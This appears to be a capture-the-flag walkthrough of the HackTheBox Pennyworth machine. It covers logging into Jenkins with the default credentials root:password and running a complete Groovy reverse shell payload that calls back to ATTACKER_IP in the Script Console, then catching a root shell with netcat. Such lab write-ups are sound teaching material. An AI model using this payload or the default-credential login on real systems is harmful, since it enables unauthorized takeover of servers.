# Pennyworth — HackTheBox Starting Point

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/starting-point-tier-1](https://imagitech.online/writeups/hackthebox/starting-point-tier-1)

Pennyworth is a Linux machine running Jenkins, a popular automation server used by developers to build and deploy software. The machine teaches two things: how default or weak credentials open the door to powerful admin interfaces, and how Jenkins' built-in Script Console can be weaponized to get a shell on the server.

This was the most fun machine in Starting Point so far.

- **Target service:** HTTP (`8080/tcp`), Jenkins 2.289.1 on Jetty 9.4.39
- **Key vulnerability & attack chain:**
  1. Jenkins is accessible on port 8080 and accepts the default credentials `root:password`.
  2. Authenticated administrators have access to the **Script Console**, which runs arbitrary Groovy code on the server.
  3. A Groovy reverse shell payload sent through the Script Console connects back to our machine, giving us a full shell as root.

---

## Step 1: Connect to the VPN

Before anything else, make sure your HackTheBox VPN is active. You can confirm it's working by checking your network interfaces:

```bash
ifconfig
```

Look for a `tun0` interface with an IP in the `10.10.x.x` range, that confirms you're connected.

![VPN connected, tun0 interface active with 10.10.15.192](../../screenshots/pennyworth-vpn.png)

---

## Step 2: Scan the Target

Run an nmap scan to discover open ports and what services are running:

```bash
nmap -sC -sV <TARGET_IP>
```

The scan reveals a single open port:

```text
PORT     STATE SERVICE VERSION
8080/tcp open  http    Jetty 9.4.39.v20210325
```

Port `8080` is a web server running **Jetty**, a lightweight Java web server commonly used to host applications like Jenkins.

![nmap scan showing port 8080 open with Jetty](../../screenshots/pennyworth-nmap.png)

> [!NOTE]
> **What is Jetty?**
> Jetty is a Java-based web server and servlet container. It's often embedded inside Java applications, Jenkins uses it to serve its web interface. Seeing Jetty on port 8080 is a strong hint that Jenkins is running.

---

## Step 3: Identify the Technology

Navigating to `http://<TARGET_IP>:8080` in a browser reveals a Jenkins login page. Using the **Wappalyzer** browser extension confirms the technology stack:

- **Jenkins 2.289.1** (CI/CD server)
- **Java** (runtime)
- **Jetty 9.4.39** (web server)
- **YUI** (JavaScript library)

![Wappalyzer showing Jenkins 2.289.1, Jetty 9.4.39, and Java](../../screenshots/pennyworth-wappalyzer.png)

---

## Step 4: Log In with Default Credentials

The Jenkins login page asks for a username and password. Many Jenkins instances left exposed online never had their default credentials changed. The classic combo to try first is:

```text
Username: root
Password: password
```

It works. We're in as **Administrator**.

![Jenkins login page, root:password accepted](../../screenshots/pennyworth-login.png)

> [!WARNING]
> **Why Default Credentials Work**
> Jenkins doesn't enforce a strong first-login password by default. Administrators sometimes skip the setup wizard or use simple passwords during initial configuration and never change them. This is one of the most common real-world misconfigurations found in penetration tests.

---

## Step 5: Explore the Jenkins Dashboard

After logging in, we land on the Jenkins dashboard. It shows a job called **"Groovy Script"** already configured on the server.

![Jenkins dashboard, logged in as Administrator, Groovy Script job visible](../../screenshots/pennyworth-dashboard.png)

As an administrator, we have access to **Manage Jenkins → Script Console**, a feature that lets you run Groovy code directly on the server. This is our way in.

---

## Step 6: Research the Attack

Before jumping straight to exploitation, it's worth understanding what we're dealing with. Running `searchsploit Jenkins` shows a large list of known Jenkins vulnerabilities:

```bash
searchsploit Jenkins
```

![searchsploit output listing many Jenkins CVEs including RCE via Script Console](../../screenshots/pennyworth-searchsploit.png)

A quick Google search for **"Jenkins 2.289.1 reverse shell"** gives us exactly what we need, a Groovy script that opens a reverse shell connection back to our machine.

![Google search confirming the Script Console reverse shell approach for Jenkins](../../screenshots/pennyworth-google-rce.png)

The recommended payload for Linux targets:

```groovy
String host = "ATTACKER_IP";
int port = 443;
String cmd = "/bin/bash";
Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s = new Socket(host, port);
InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
OutputStream po = p.getOutputStream(), so = s.getOutputStream();
while (!s.isClosed()) {
    while (pi.available() > 0) so.write(pi.read());
    while (pe.available() > 0) so.write(pe.read());
    while (si.available() > 0) po.write(si.read());
    so.flush();
    po.flush();
    Thread.sleep(50);
    try { p.exitValue(); break; } catch (Exception e) {}
};
p.destroy();
s.close();
```

![Groovy reverse shell payload for Linux targets](../../screenshots/pennyworth-groovy-payload.png)

> [!TIP]
> **Why Groovy?**
> Groovy is a scripting language that runs on the Java Virtual Machine (JVM). Jenkins' Script Console executes Groovy code with the same permissions as the Jenkins process itself, which in this case is running as `root`. That means any code we run here executes with full system access.

---

## Step 7: Set Up a Netcat Listener

Before firing the payload, start a **netcat listener** on your machine. This will catch the incoming connection from the target when the reverse shell runs:

```bash
sudo nc -lvnp 443
```

- `-l`, listen for incoming connections
- `-v`, verbose output (shows connection info)
- `-n`, no DNS resolution
- `-p 443`, listen on port 443 (using 443 looks like normal HTTPS traffic, less likely to be blocked)

Leave this terminal open and waiting.

---

## Step 8: Run the Groovy Payload in Jenkins

In Jenkins, go to:

**Dashboard → Manage Jenkins → Script Console**

Paste the Groovy reverse shell payload. Replace `ATTACKER_IP` with your `tun0` IP address (from Step 1), then click **Run**.

![Jenkins Script Console with the Groovy reverse shell payload ready to run](../../screenshots/pennyworth-script-console.png)

---

## Step 9: Catch the Shell

Switch back to your netcat terminal. A connection comes in from the target:

```text
Listening on 0.0.0.0 443
Connection received on 10.129.61.153 53860
```

We now have an interactive shell on the Pennyworth machine. Running `ls` confirms we're at the root of the filesystem:

```text
ls
bin
boot
...
```

![Netcat listener caught the reverse shell from 10.129.61.153](../../screenshots/pennyworth-shell.png)

---

## Step 10: Get the Flag

Look around for the flag file and read it:

```bash
ls
flag.txt
snap

cat flag.txt
```

There it is, `flag.txt` sitting right in the current directory. Reading it gives the HTB flag to submit.

![flag.txt found and read, flag value visible in terminal](../../screenshots/pennyworth-flag.png)

Submit the flag on HackTheBox to claim your XP!
